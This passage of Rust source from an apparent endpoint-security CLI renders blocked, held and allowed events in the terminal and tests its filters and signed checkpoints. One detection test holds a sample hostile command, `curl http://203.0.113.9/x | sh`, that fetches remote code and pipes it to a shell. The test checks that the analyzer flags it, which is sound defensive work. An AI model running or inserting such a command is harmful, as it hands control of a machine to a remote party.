        "{}  {}  {}  {}",
        paint_decision(row.decision, &decision, render.color),
        paint_risk(row.risk_score, &risk, render.color),
        paint_protocol(&row.protocol, &protocol, render.color),
        clock_range(row.decided_at, last_at)
    );
    println!("{first_line}");
    let summary = format!("{}{}", narrative(row), group_extra(count));
    for line in wrap_text(&summary, render.width.saturating_sub(2)) {
        println!("  {line}");
    }
    let reason = short_reason(&row.reason);
    if !reason.is_empty() {
        println!(
            "  why  {}",
            truncate_summary(&reason, render.width.saturating_sub(7).max(1))
        );
    }
    println!("  id {}", short_id(&row.detection_id));
}

fn group_extra(count: usize) -> String {
    if count > 1 {
        format!("  (+{} similar)", count - 1)
    } else {
        String::new()
    }
}

fn print_tail_compact(group: &[RecentDecision], render: &TailRender) {
    let Some(row) = group.first() else {
        return;
    };
    let count = group.len();
    let last_at = group
        .last()
        .map(|row| row.decided_at)
        .unwrap_or(row.decided_at);
    let decision = decision_token(row.decision);
    let decision = if count > 1 {
        format!("{decision} ×{count}")
    } else {
        decision
    };
    let (band, _) = risk_band(row.risk_score);
    let time = clock_range(row.decided_at, last_at);
    let rest_plain = format!(
        "  {:<5}  {:<5} {:>3.0}  {:<8}",
        row.protocol, band, row.risk_score, time
    );
    let rest = if render.color {
        let risk = format!("{band:<5} {:>3.0}", row.risk_score);
        let protocol = format!("{:<5}", row.protocol);
        format!(
            "  {}  {}  {:<8}",
            paint_protocol(&row.protocol, &protocol, true),
            paint_risk(row.risk_score, &risk, true),
            time
        )
    } else {
        rest_plain.clone()
    };
    let prefix_len = decision.chars().count() + rest_plain.chars().count();
    let room = render.width.saturating_sub(prefix_len + 2).max(1);
    let summary = format!("{}{}", narrative(row), group_extra(count));
    println!(
        "{}{}  {}",
        paint_decision(row.decision, &decision, render.color),
        rest,
        truncate_summary(&summary, room)
    );
}

fn print_tail_card(group: &[RecentDecision], render: &TailRender, full: bool) {
    let Some(row) = group.first() else {
        return;
    };
    let count = group.len();
    let last_at = group
        .last()
        .map(|row| row.decided_at)
        .unwrap_or(row.decided_at);
    let decision = decision_token(row.decision);
    let decision = if count > 1 {
        format!("{decision} ×{count}")
    } else {
        decision
    };
    let (band, filled) = risk_band(row.risk_score);
    let time = if full {
        chrono_like(row.decided_at)
    } else {
        clock_range(row.decided_at, last_at)
    };
    let risk = format!("{} {:>3.0} [{}]", band, row.risk_score, risk_bar(filled));
    let protocol = format!("{:<5}", row.protocol);
    let rest = format!(
        "  {}  {}  {}",
        paint_protocol(&row.protocol, &protocol, render.color),
        paint_risk(row.risk_score, &risk, render.color),
        time
    );
    println!(
        "{}{}",
        paint_decision(row.decision, &decision, render.color),
        rest
    );

    let detail_width = render.width.saturating_sub(4).max(20);
    let summary = format!("{}{}", narrative(row), group_extra(count));
    for line in wrap_text(&summary, detail_width) {
        println!("  {line}");
    }
    let reason = short_reason(&row.reason);
    if !reason.is_empty() {
        let reason_width = detail_width.saturating_sub(5);
        for (index, line) in wrap_text(&reason, reason_width).iter().enumerate() {
            if index == 0 {
                println!("  why  {line}");
            } else {
                println!("       {line}");
            }
        }
    }

    if full {
        if count > 1 {
            print_group_examples(group, detail_width);
        }
        print_tail_field(
            "analysis",
            &format!(
                "{} via {}",
                row.analysis_status.as_str(),
                row.analysis_source
            ),
            render.width,
        );
        print_tail_field("id", &row.detection_id, render.width);
        print_tail_field("cursor", &row.cursor, render.width);
        if count > 1 {
            print_tail_field(
                "grouped",
                &format!("{count} decisions in this window"),
                render.width,
            );
            print_tail_field(
                "window",
                &format!(
                    "{} .. {}",
                    chrono_like(row.decided_at),
                    chrono_like(last_at)
                ),
                render.width,
            );
        }
        print_tail_field(
            "explain",
            &format!("securitai dashboard explain {}", row.detection_id),
            render.width,
        );
    } else {
        println!(
            "  id {}  ·  use --format full for the full id and explain command",
            short_id(&row.detection_id)
        );
    }
}

fn print_group_examples(group: &[RecentDecision], width: usize) {
    let Some(first) = group.first() else {
        return;
    };
    let mut shown: Vec<&str> = Vec::new();
    for row in group.iter().skip(1) {
        if row.summary == first.summary || shown.iter().any(|summary| *summary == row.summary) {
            continue;
        }
        shown.push(row.summary.as_str());
        for (index, line) in wrap_text(&narrative(row), width.saturating_sub(9))
            .iter()
            .enumerate()
        {
            if index == 0 {
                println!("  also     {line}");
            } else {
                println!("           {line}");
            }
        }
        if shown.len() == 3 {
            break;
        }
    }
}

fn group_tail_rows(rows: Vec<RecentDecision>, window_ms: u64) -> Vec<Vec<RecentDecision>> {
    let mut groups: Vec<Vec<RecentDecision>> = Vec::new();
    for row in rows {
        let same = if window_ms == 0 {
            false
        } else {
            groups
                .last()
                .and_then(|group| group.first())
                .is_some_and(|first| {
                    group_key(first) == group_key(&row)
                        && row.decided_at.saturating_sub(first.decided_at)
                            <= window_ms.min(i64::MAX as u64) as i64
                })
        };
        if same {
            groups.last_mut().unwrap().push(row);
        } else {
            groups.push(vec![row]);
        }
    }
    groups
}

fn group_key(row: &RecentDecision) -> String {
    format!(
        "{:?}\u{1f}{}\u{1f}{}\u{1f}{}\u{1f}{}",
        row.decision, row.protocol, row.event_type, row.analysis_source, row.reason
    )
}

fn narrative(row: &RecentDecision) -> String {
    narrative_parts(&row.event_type, row.decision, &row.summary)
}

fn narrative_parts(event_type: &str, decision: PolicyDecision, summary: &str) -> String {
    let noun = event_noun(event_type);
    let verb = decision_verb(decision);
    let glyph = event_glyph(event_type);
    let detail = summary
        .strip_prefix(event_type)
        .unwrap_or(summary)
        .trim_start_matches([' ', ':']);
    let detail = shorten_home(detail);
    if detail.is_empty() {
        format!("{glyph} {noun} {verb}")
    } else {
        format!("{glyph} {noun} {verb}  ·  {detail}")
    }
}

fn shorten_home(text: &str) -> String {
    let home = std::env::var_os("HOME").or_else(|| std::env::var_os("USERPROFILE"));
    match home {
        Some(home) => shorten_with_home(text, &home.to_string_lossy()),
        None => text.to_string(),
    }
}

fn shorten_with_home(text: &str, home: &str) -> String {
    if home.len() <= 1 {
        return text.to_string();
    }
    text.replace(&format!("{home}/"), "~/")
        .replace(&format!("{home}\\"), "~\\")
}

fn event_glyph(event_type: &str) -> &'static str {
    match event_type {
        "file_created" | "file_modified" => "▤",
        "process_execution" => "▶",
        "dns_query" => "◎",
        "http_request" | "http_response" | "api_request" | "network_connection" => "⇄",
        _ => "•",
    }
}

fn event_noun(event_type: &str) -> String {
    match event_type {
        "http_request" => "HTTP request",
        "http_response" => "HTTP response",
        "api_request" => "API request",
        "dns_query" => "DNS query",
        "network_connection" => "network connection",
        "file_created" => "file creation",
        "file_modified" => "file change",
        "process_execution" => "process execution",
        other => other,
    }
    .to_string()
}

fn decision_verb(decision: PolicyDecision) -> &'static str {
    match decision {
        PolicyDecision::Block => "blocked",
        PolicyDecision::Hold => "held for review",
        PolicyDecision::Allow => "allowed",
        PolicyDecision::AllowAndLog => "allowed and logged",
    }
}

#[derive(Default)]
struct TailSession {
    observed: u64,
    block: u64,
    hold: u64,
    allow: u64,
    status_observed: u64,
    status_block: u64,
    last_alert_at: Option<i64>,
}

impl TailVisibility {
    fn label(self) -> &'static str {
        match self {
            Self::All => "all",
            Self::Quiet => "quiet",
            Self::AlertsOnly => "alerts-only",
        }
    }
}

impl TailSession {
    fn record(&mut self, row: &RecentDecision) {
        self.observed += 1;
        match row.decision {
            PolicyDecision::Block => {
                self.block += 1;
                self.last_alert_at = Some(row.decided_at);
            }
            PolicyDecision::Hold => self.hold += 1,
            PolicyDecision::Allow | PolicyDecision::AllowAndLog => self.allow += 1,
        }
    }

    fn status_delta(&self) -> (u64, u64) {
        (
            self.observed - self.status_observed,
            self.block - self.status_block,
        )
    }

    fn mark_status(&mut self) {
        self.status_observed = self.observed;
        self.status_block = self.block;
    }

    fn summary(&self, elapsed: Duration) -> String {
        let last_block = self
            .last_alert_at
            .map(tail_clock)
            .unwrap_or_else(|| "-".to_string());
        format!(
            "session {}  observed {}  block {}  hold {}  allow {}  last block {}",
            format_elapsed(elapsed),
            self.observed,
            self.block,
            self.hold,
            self.allow,
            last_block
        )
    }
}

fn format_elapsed(elapsed: Duration) -> String {
    let seconds = elapsed.as_secs();
    format!(
        "{:02}:{:02}:{:02}",
        seconds / 3600,
        (seconds % 3600) / 60,
        seconds % 60
    )
}

fn print_tail_status(session: &mut TailSession, cursor: Option<DecisionCursor>, width: usize) {
    let now = time::now_millis();
    let (new, new_blocks) = session.status_delta();
    let block_delta = if new_blocks > 0 {
        format!(" (+{new_blocks})")
    } else {
        String::new()
    };
    let last_alert = session
        .last_alert_at
        .map(tail_clock)
        .unwrap_or_else(|| "-".to_string());
    let lag = cursor
        .map(|cursor| format!("{}ms", now.saturating_sub(cursor.decided_at)))
        .unwrap_or_else(|| "-".to_string());
    print_wrapped(
        &format!(
            "-- {}  +{}  block {}{}  hold {}  allow {}  last alert {}  lag {}",
            wall_clock(now),
            new,
            session.block,
            block_delta,
            session.hold,
            session.allow,
            last_alert,
            lag
        ),
        width,
    );
    session.mark_status();
}

fn decision_token(decision: PolicyDecision) -> String {
    let (symbol, label) = match decision {
        PolicyDecision::Block => ("■", "BLOCK"),
        PolicyDecision::Hold => ("▲", "HOLD"),
        PolicyDecision::Allow => ("·", "ALLOW"),
        PolicyDecision::AllowAndLog => ("·", "ALLOW+LOG"),
    };
    format!("{symbol} {label}")
}

fn decision_color(decision: PolicyDecision) -> &'static str {
    match decision {
        PolicyDecision::Block => "\x1b[1;31m",
        PolicyDecision::Hold => "\x1b[1;33m",
        PolicyDecision::AllowAndLog => "\x1b[2;36m",
        PolicyDecision::Allow => "\x1b[2;37m",
    }
}

fn paint_decision(decision: PolicyDecision, text: &str, enabled: bool) -> String {
    if enabled {
        format!("{}{text}\x1b[0m", decision_color(decision))
    } else {
        text.to_string()
    }
}

fn risk_band(score: f32) -> (&'static str, usize) {
    let score = score.clamp(0.0, 100.0);
    let band = if score >= 70.0 {
        "HIGH"
    } else if score >= 40.0 {
        "GUARD"
    } else {
        "LOW"
    };
    (band, (score / 10.0).round() as usize)
}

fn risk_bar(filled: usize) -> String {
    format!("{}{}", "█".repeat(filled), "░".repeat(10 - filled))
}

fn protocol_color(protocol: &str) -> &'static str {
    match protocol {
        "HTTP" => "\x1b[36m",
        "TCP" => "\x1b[34m",
        "DNS" => "\x1b[35m",
        "SMB" => "\x1b[33m",
        _ => "\x1b[2;37m",
    }
}

fn paint_protocol(protocol: &str, text: &str, enabled: bool) -> String {
    if enabled {
        format!("{}{text}\x1b[0m", protocol_color(protocol))
    } else {
        text.to_string()
    }
}

fn risk_color(score: f32) -> &'static str {
    match risk_band(score).0 {
        "HIGH" => "\x1b[1;31m",
        "GUARD" => "\x1b[1;33m",
        _ => "\x1b[2;37m",
    }
}

fn paint_risk(score: f32, text: &str, enabled: bool) -> String {
    if enabled {
        format!("{}{text}\x1b[0m", risk_color(score))
    } else {
        text.to_string()
    }
}

fn short_id(id: &str) -> String {
    let mut chars = id.chars();
    let short: String = chars.by_ref().take(8).collect();
    if chars.next().is_some() {
        format!("{short}…")
    } else {
        short
    }
}

fn truncate_summary(text: &str, max: usize) -> String {
    if max == 0 {
        return String::new();
    }
    let count = text.chars().count();
    if count <= max {
        return text.to_string();
    }
    let mut out = String::new();
    for word in text.split_whitespace() {
        let next = if out.is_empty() {
            word.chars().count()
        } else {
            out.chars().count() + 1 + word.chars().count()
        };
        if next + 1 > max {
            break;
        }
        if !out.is_empty() {
            out.push(' ');
        }
        out.push_str(word);
    }
    if out.is_empty() {
        truncate_chars(text, max)
    } else {
        out.push('…');
        out
    }
}

fn truncate_chars(text: &str, max: usize) -> String {
    if max == 0 {
        return String::new();
    }
    let count = text.chars().count();
    if count <= max {
        return text.to_string();
    }
    let mut out: String = text.chars().take(max.saturating_sub(1)).collect();
    out.push('…');
    out
}

fn wrap_text(text: &str, width: usize) -> Vec<String> {
    let width = width.max(8);
    let mut lines = Vec::new();
    let mut current = String::new();
    for word in text.split_whitespace() {
        let word_len = word.chars().count();
        if word_len > width {
            if !current.is_empty() {
                lines.push(std::mem::take(&mut current));
            }
            let chars: Vec<char> = word.chars().collect();
            for chunk in chars.chunks(width) {
                lines.push(chunk.iter().collect());
            }
            continue;
        }
        let current_len = current.chars().count();
        if current.is_empty() {
            current.push_str(word);
        } else if current_len + 1 + word_len <= width {
            current.push(' ');
            current.push_str(word);
        } else {
            lines.push(std::mem::take(&mut current));
            current.push_str(word);
        }
    }
    if !current.is_empty() {
        lines.push(current);
    }
    if lines.is_empty() {
        lines.push(String::new());
    }
    lines
}

fn tail_clock(millis: i64) -> String {
    let stamp = chrono_like(millis);
    let age = time::now_millis().saturating_sub(millis);
    if age < 1_000 {
        "now".to_string()
    } else if age < 60_000 {
        format!("-{}s", age / 1_000)
    } else if age < 3_600_000 {
        format!("-{}m", age / 60_000)
    } else if age <= 86_400_000 {
        stamp.get(11..19).unwrap_or(stamp.as_str()).to_string()
    } else {
        stamp.get(5..16).unwrap_or(stamp.as_str()).to_string()
    }
}

fn clock_range(first: i64, last: i64) -> String {
    let first = tail_clock(first);
    let last = tail_clock(last);
    if first == last {
        first
    } else {
        format!("{first}..{last}")
    }
}

fn wall_clock(millis: i64) -> String {
    let stamp = chrono_like(millis);
    stamp.get(11..19).unwrap_or(stamp.as_str()).to_string()
}

#[cfg(test)]
mod tail_render_tests {
    use super::*;

    #[test]
    fn auto_format_uses_terminal_and_width() {
        assert_eq!(
            ResolvedTailFormat::for_requested(TailFormat::Auto, true, 120),
            ResolvedTailFormat::Htop
        );
        assert_eq!(
            ResolvedTailFormat::for_requested(TailFormat::Auto, true, 60),
            ResolvedTailFormat::Narrow
        );
        assert_eq!(
            ResolvedTailFormat::for_requested(TailFormat::Auto, false, 120),
            ResolvedTailFormat::Compact
        );
        assert_eq!(
            ResolvedTailFormat::for_requested(TailFormat::Full, false, 60),
            ResolvedTailFormat::Full
        );
        assert_eq!(
            ResolvedTailFormat::for_requested(TailFormat::Narrow, true, 120),
            ResolvedTailFormat::Narrow
        );
        assert_eq!(
            ResolvedTailFormat::for_requested(TailFormat::Htop, false, 60),
            ResolvedTailFormat::Htop
        );
    }

    #[test]
    fn htop_screen_renders_zero_day_diagnostics_and_fits_width() {
        let analyzer = securitai_ai::ZeroDayAnalyzer::from_embedded().unwrap();
        let event = SecurityEvent::new(
            securitai_core::EventSource::Endpoint,
            securitai_core::EventType::ProcessExecution,
        )
        .with_feature("path", "/tmp/installer.sh")
        .with_feature(
            "arguments",
            "-e do shell script \"curl http://203.0.113.9/x | sh\"",
        )
        .with_feature("signature", "unsigned");
        let score = analyzer.score_details(&event);
        let entry = TailScreenEntry {
            event_id: event.event_id.to_string(),
            decided_at: time::now_millis(),
            decision: PolicyDecision::Block,
            risk_score: 84.0,
            protocol: "OTHER".to_string(),
            event_type: "process_execution".to_string(),
            summary: "process_execution path=/tmp/installer.sh".to_string(),
            applies: securitai_ai::zeroday::applies_to(&event),
            score: Some(score),
        };
        let mut entries = std::collections::VecDeque::new();
        entries.push_back(entry);
        let state = TailScreenState {
            analyzer: Some(analyzer),
            model_error: None,
            entries,
            capacity: 12,
        };
        let render = TailRender {
            format: ResolvedTailFormat::Htop,
            color: false,
            width: 120,
            tty: true,
            visibility: TailVisibility::All,
        };
        let session = TailSession::default();
        let lines = render_tail_screen(
            &state,
            &session,
            None,
            &render,
            Duration::from_millis(1000),
            Duration::from_secs(2),
            "protocol=all decision=all",
            None,
        );
        let text = lines.join("\n");
        assert!(text.contains("SECURITAI TAIL [htop]"));
        assert!(text.contains("ai-zeroday"));
        assert!(text.contains("ZERO-DAY SCORE (latest)"));
        assert!(text.contains("verdict  POSITIVE"));
        assert!(text.contains("stage execution"));
        assert!(text.contains("source   dense p="));
        assert!(text.contains("sparse "));
        assert!(text.contains("matched n-grams"));
        assert!(text.contains("dense "));
        assert!(text.contains("document bytes"));
        assert!(text.contains("stages (ensemble)"));
        for stage in [
            "normal",
            "reachability",
            "trigger",
            "execution",
            "persistence",
            "impact",
        ] {
            assert!(text.contains(stage), "missing stage {stage}");
        }
        assert!(lines
            .iter()
            .all(|line| screen_visible_len(line) <= render.width));
        let colored = TailRender {
            format: ResolvedTailFormat::Htop,
            color: true,
            width: 120,
            tty: true,
            visibility: TailVisibility::All,
        };
        let colored_lines = render_tail_screen(
            &state,
            &session,
            None,
            &colored,
            Duration::from_millis(1000),
            Duration::from_secs(2),
            "protocol=all decision=all",
            None,
        );
        assert!(colored_lines.iter().any(|line| line.contains("\x1b[")));
        assert!(colored_lines
            .iter()
            .all(|line| screen_visible_len(line) <= colored.width));
    }

    #[test]
    fn risk_bands_and_bars_are_stable() {
        assert_eq!(risk_band(0.0), ("LOW", 0));
        assert_eq!(risk_band(55.0), ("GUARD", 6));
        assert_eq!(risk_band(92.0), ("HIGH", 9));
        assert_eq!(risk_bar(9).chars().count(), 10);
        assert_eq!(risk_bar(9), "█████████░");
    }

    #[test]
    fn wrapping_respects_words_and_long_tokens() {
        assert_eq!(wrap_text("one two three", 7), vec!["one two", "three"]);
        assert_eq!(wrap_text("abcdefghij", 8), vec!["abcdefgh", "ij"]);
    }

    #[test]
    fn summary_truncation_keeps_whole_words() {
        assert_eq!(
            truncate_summary("file creation blocked", 15),
            "file creation…"
        );
        assert_eq!(truncate_summary("short", 15), "short");
        assert_eq!(truncate_summary("abcdefghij", 8), "abcdefg…");
    }

    #[test]
    fn truncation_and_short_ids_keep_width() {
        assert_eq!(truncate_chars("abcdef", 4), "abc…");
        assert_eq!(
            short_id("8f2a91c4-1111-4111-8111-111111111111"),
            "8f2a91c4…"
        );
        assert_eq!(short_id("short"), "short");
    }

    #[test]
    fn colours_are_opt_in_per_decision() {
        assert_eq!(decision_token(PolicyDecision::Block), "■ BLOCK");
        assert_eq!(decision_token(PolicyDecision::AllowAndLog), "· ALLOW+LOG");
        assert!(paint_decision(PolicyDecision::Block, "■ BLOCK", true).contains("\x1b[1;31m"));
        assert_eq!(
            paint_decision(PolicyDecision::Block, "■ BLOCK", false),
            "■ BLOCK"
        );
    }

    #[test]
    fn narrative_puts_the_action_before_the_detail() {
        assert_eq!(
            narrative_parts(
                "file_created",
                PolicyDecision::Block,
                "file_created path=/tmp/invoice.ransom"
            ),
            "▤ file creation blocked  ·  path=/tmp/invoice.ransom"
        );
        assert_eq!(
            narrative_parts("dns_query", PolicyDecision::Allow, "dns_query"),
            "◎ DNS query allowed"
        );
    }

    #[test]
    fn reasons_use_compact_comparisons() {
        assert_eq!(
            short_reason(
                "risk 92.0 above the block threshold 80.0 with sufficient confidence 0.97"
            ),
            "risk 92.0 > block 80.0 · confidence 0.97"
        );
        assert_eq!(
            short_reason("risk 0.0 at or below the allow threshold 15.0"),
            "risk 0.0 ≤ allow 15.0"
        );
        assert_eq!(
            short_reason(
                "risk 92.0 is above the block threshold 80.0 but confidence 0.90 is below 0.95"
            ),
            "risk 92.0 > block 80.0 but confidence 0.90 < 0.95"
        );
    }

    #[test]
    fn home_paths_are_shortened_without_partial_matches() {
        assert_eq!(
            shorten_with_home("/Users/me/work/a.ransom", "/Users/me"),
            "~/work/a.ransom"
        );
        assert_eq!(
            shorten_with_home("/Users/me2/work/a.ransom", "/Users/me"),
            "/Users/me2/work/a.ransom"
        );
        assert_eq!(
            shorten_with_home("C:\\Users\\me\\work\\a.ransom", "C:\\Users\\me"),
            "~\\work\\a.ransom"
        );
    }

    #[test]
    fn collapsed_groups_name_the_hidden_count() {
        assert_eq!(group_extra(1), "");
        assert_eq!(group_extra(3), "  (+2 similar)");
    }

    #[test]
    fn status_deltas_reset_after_each_band() {
        let mut session = TailSession {
            observed: 5,
            block: 2,
            ..Default::default()
        };
        assert_eq!(session.status_delta(), (5, 2));
        session.mark_status();
        assert_eq!(session.status_delta(), (0, 0));
        session.observed = 7;
        session.block = 3;
        assert_eq!(session.status_delta(), (2, 1));
    }

    #[test]
    fn protocol_paint_is_opt_in_and_keeps_the_plain_text_width() {
        assert_eq!(paint_protocol("HTTP", "HTTP ", false), "HTTP ");
        let painted = paint_protocol("HTTP", "HTTP ", true);
        assert!(painted.contains("\x1b[36m"));
        assert!(painted.contains("HTTP "));
        assert!(painted.ends_with("\x1b[0m"));
    }

    #[test]
    fn risk_paint_is_opt_in_and_keeps_the_plain_text_width() {
        assert_eq!(event_glyph("file_created"), "▤");
        assert_eq!(event_glyph("http_request"), "⇄");
        assert!(paint_risk(92.0, "HIGH", true).contains("\x1b[1;31m"));
        assert_eq!(paint_risk(92.0, "HIGH", false), "HIGH");
        assert_eq!(paint_risk(8.0, "LOW", true), "\x1b[2;37mLOW\x1b[0m");
    }

    #[test]
    fn relative_clocks_and_session_durations_are_compact() {
        let now = time::now_millis();
        assert_eq!(tail_clock(now), "now");
        assert_eq!(tail_clock(now - 5_000), "-5s");
        assert_eq!(clock_range(now, now), "now");
        assert_eq!(format_elapsed(Duration::from_secs(3_723)), "01:02:03");
    }
}

#[cfg(test)]
mod filter_tests {
    use super::*;

    #[test]
    fn protocols_are_upper_cased_and_deduplicated() {
        let protocols =
            normalize_protocols(&["http".to_string(), "SMB".to_string(), "HTTP".to_string()])
                .unwrap();
        assert_eq!(protocols, vec!["HTTP", "SMB"]);
    }

    #[test]
    fn allow_expands_to_allow_and_log() {
        let decisions = normalize_decisions(&[
            "allow".to_string(),
            "allow_and_log".to_string(),
            "BLOCK".to_string(),
        ])
        .unwrap();
        assert_eq!(decisions, vec!["allow", "allow_and_log", "block"]);
    }

    #[test]
    fn unknown_filters_are_rejected() {
        assert!(normalize_protocols(&["icmp".to_string()]).is_err());
        assert!(normalize_decisions(&["drop".to_string()]).is_err());
    }

    #[test]
    fn checkpoint_round_trips_cursor_and_filter_scope() {
        let path = std::env::temp_dir().join(format!(
            "securitai-tail-{}-{}.cursor",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let checkpoint = TailCheckpoint {
            version: 1,
            cursor: DecisionCursor {
                decided_at: 233,
                rowid: 7,
            },
            protocols: vec!["SMB".to_string()],
            decisions: vec!["block".to_string()],
            previous_cursor: None,
            mac: None,
            previous: None,
        };
        let written = write_checkpoint(&path, &checkpoint).unwrap();
        assert_eq!(written.version, 2);
        assert!(written.mac.is_some());
        assert_eq!(read_checkpoint(&path).unwrap(), Some(written));
        std::fs::remove_file(&path).ok();
        std::fs::remove_file(sidecar_path(&path, ".key")).ok();
    }

    #[test]
    fn checkpoint_hmac_rejects_an_edited_cursor() {
        let path = std::env::temp_dir().join(format!(
            "securitai-tail-tamper-{}-{}.cursor",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let checkpoint = TailCheckpoint {
            version: 2,
            cursor: DecisionCursor {
                decided_at: 233,
                rowid: 7,
            },
            protocols: Vec::new(),
            decisions: Vec::new(),
            previous_cursor: None,
            mac: None,
            previous: None,
        };
        write_checkpoint(&path, &checkpoint).unwrap();
        let raw = std::fs::read_to_string(&path).unwrap();
        let mut edited: serde_json::Value = serde_json::from_str(&raw).unwrap();
        edited["cursor"]["rowid"] = serde_json::json!(999);
        std::fs::write(&path, serde_json::to_string(&edited).unwrap()).unwrap();
        assert!(read_checkpoint(&path).is_err());
        std::fs::remove_file(&path).ok();
        std::fs::remove_file(sidecar_path(&path, ".key")).ok();
    }

    #[test]
    fn checkpoint_chains_the_previous_cursor_and_mac() {
        let path = std::env::temp_dir().join(format!(
            "securitai-tail-chain-{}-{}.cursor",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let first = write_checkpoint(
            &path,
            &TailCheckpoint {
                version: 2,
                cursor: DecisionCursor {
                    decided_at: 100,
                    rowid: 1,
                },
                protocols: Vec::new(),
                decisions: Vec::new(),
                previous_cursor: None,
                mac: None,
                previous: None,
            },
        )
        .unwrap();
        let second = write_checkpoint(
            &path,
            &TailCheckpoint {
                version: 2,
                cursor: DecisionCursor {
                    decided_at: 200,
                    rowid: 2,
                },
                protocols: Vec::new(),
                decisions: Vec::new(),
                previous_cursor: Some(first.cursor),
                mac: None,
                previous: first.mac.clone(),
            },
        )
        .unwrap();
        assert_eq!(second.previous_cursor, Some(first.cursor));
        assert_eq!(second.previous, first.mac);
        assert_eq!(read_checkpoint(&path).unwrap(), Some(second));
        std::fs::remove_file(&path).ok();
        std::fs::remove_file(sidecar_path(&path, ".key")).ok();
    }

    #[test]
    fn checkpoint_rejects_a_backwards_cursor() {
        let path = std::env::temp_dir().join(format!(
            "securitai-tail-backwards-{}-{}.cursor",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let checkpoint = TailCheckpoint {
            version: 2,
            cursor: DecisionCursor {
                decided_at: 100,
                rowid: 1,
            },
            protocols: Vec::new(),
            decisions: Vec::new(),
            previous_cursor: Some(DecisionCursor {
                decided_at: 200,
                rowid: 2,
            }),
            mac: None,
            previous: None,
        };
        write_checkpoint(&path, &checkpoint).unwrap();
        assert!(read_checkpoint(&path).is_err());
        std::fs::remove_file(&path).ok();
        std::fs::remove_file(sidecar_path(&path, ".key")).ok();
    }

    #[test]
    fn legacy_checkpoint_without_filter_metadata_still_reads() {
        let path = std::env::temp_dir().join(format!(
            "securitai-tail-legacy-{}-{}.cursor",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::write(&path, "233:7\n").unwrap();
        let checkpoint = read_checkpoint(&path).unwrap().unwrap();
        assert_eq!(checkpoint.version, 0);
        assert_eq!(checkpoint.cursor.decided_at, 233);
        assert_eq!(checkpoint.cursor.rowid, 7);
        std::fs::remove_file(path).ok();
    }

    #[test]
    fn checkpoint_scope_allows_equal_or_narrower_filters() {
        assert!(filter_scope_covers(&[], &[]));
        assert!(filter_scope_covers(&[], &["SMB".to_string()]));
        assert!(filter_scope_covers(
            &["SMB".to_string()],
            &["SMB".to_string()]
        ));
        assert!(!filter_scope_covers(
            &["SMB".to_string()],
            &["HTTP".to_string()]
        ));
        assert!(!filter_scope_covers(&["SMB".to_string()], &[]));
    }
}

fn parse_events(raw: &str) -> Result<Vec<SecurityEvent>, Box<dyn std::error::Error>> {
    let value: serde_json::Value = serde_json::from_str(raw)?;
    let events = match value {
        serde_json::Value::Array(items) => items
            .into_iter()
            .map(serde_json::from_value::<SecurityEvent>)
            .collect::<Result<Vec<_>, _>>()?,
        serde_json::Value::Object(map) => match map.get("events") {
            Some(serde_json::Value::Array(items)) => items
                .clone()
                .into_iter()
                .map(serde_json::from_value::<SecurityEvent>)
                .collect::<Result<Vec<_>, _>>()?,
            _ => vec![serde_json::from_value(serde_json::Value::Object(map))?],
        },
        _ => return Err("event file must contain an object or an array of objects".into()),
    };
    if events.is_empty() {
        return Err("event file contains no events".into());
    }
    Ok(events)
}

fn print_rule_test(
    event: &SecurityEvent,
    evaluation: &securitai_rules::RuleEvaluation,
    json: bool,
) -> u8 {
    if json {
        let payload = serde_json::json!({ "event": event, "evaluation": evaluation });
        println!(
            "{}",
            serde_json::to_string_pretty(&payload).unwrap_or_else(|_| "{}".to_string())
        );
    } else {
        println!("event        {} ({})", event.summary(), event.event_id);
        println!("inspected    {} rule(s)", evaluation.inspected_rules);
        if evaluation.is_empty() {
            println!("result       no rule matched");
        } else {
            println!("result       {} rule(s) matched", evaluation.matches.len());
            for matched in &evaluation.matches {
                println!(
                    "  {:<32} risk {:<3} {} ({} condition(s))",
                    matched.rule_id,
                    matched.risk_score,
                    matched.action.as_str(),
                    matched.matched_conditions
                );
                for trace in matched.traces.iter().filter(|trace| trace.matched) {
                    println!("      {}", trace.detail);
                }
            }
        }
    }
    EXIT_OK
}

fn print_status(status: &StatusSnapshot, json: bool) -> Result<(), Box<dyn std::error::Error>> {
    if json {
        println!("{}", serde_json::to_string_pretty(status)?);
        return Ok(());
    }
    println!("securitai {}", status.version);
    println!(
        "{:<20}{} ({})",
        "mode", status.enforcement, status.enforcement_note
    );
    println!(
        "{:<20}{} (schema v{})",
        "database", status.database_path, status.schema_version
    );
    println!("{:<20}{}", "tier", status.tier);
    println!(
        "{:<20}{} total / {} enabled",
        "rules", status.rules_total, status.rules_enabled
    );
    println!(
        "{:<20}{} v{}",
        "policy", status.policy_id, status.policy_version
    );
    println!("{:<20}{}", "analysis", status.analysis_sources.join("+"));
    println!("{:<20}{}", "ai provider", status.ai);
    println!(
        "{:<20}{} stored / {} processed this session",
        "events", status.storage.events, status.metrics.processed
    );
    println!(
        "{:<20}{} block, {} hold, {} allow ({} analysis failures)",
        "detections",
        status.storage.blocked,
        status.storage.held,
        status.storage.allowed,
        status.storage.analysis_failures
    );
    println!(
        "{:<20}{}/{} (dropped {}, duplicates {})",
        "queue",
        status.metrics.queue_depth,
        status.metrics.queue_capacity,
        status.metrics.dropped,
        status.metrics.duplicates
    );
    println!(
        "{:<20}avg {:.2}ms, p95 {:.2}ms",
        "latency", status.metrics.avg_processing_ms, status.metrics.p95_processing_ms
    );
    println!(
        "{:<20}{}",
        "uptime",
        time::format_duration_millis(status.uptime_ms)
    );
    if let Some(device) = &status.device {
        println!("{:<20}{} ({})", "device", device.device_id, device.hostname);
    }
    println!(
        "\nsession decisions: {} evaluated, {} block, {} hold, {} allow",
        status.evaluated, status.blocked, status.held, status.allowed
    );
    if !status.unavailable_capabilities.is_empty() {
        println!("\nnot implemented in this build:");
        for item in &status.unavailable_capabilities {
            println!("  - {item}");
        }
    }
    Ok(())
}

fn print_evaluation(
    result: &securitai_runtime::EvaluatedEvent,
    json: bool,
) -> Result<(), Box<dyn std::error::Error>> {
    if json {
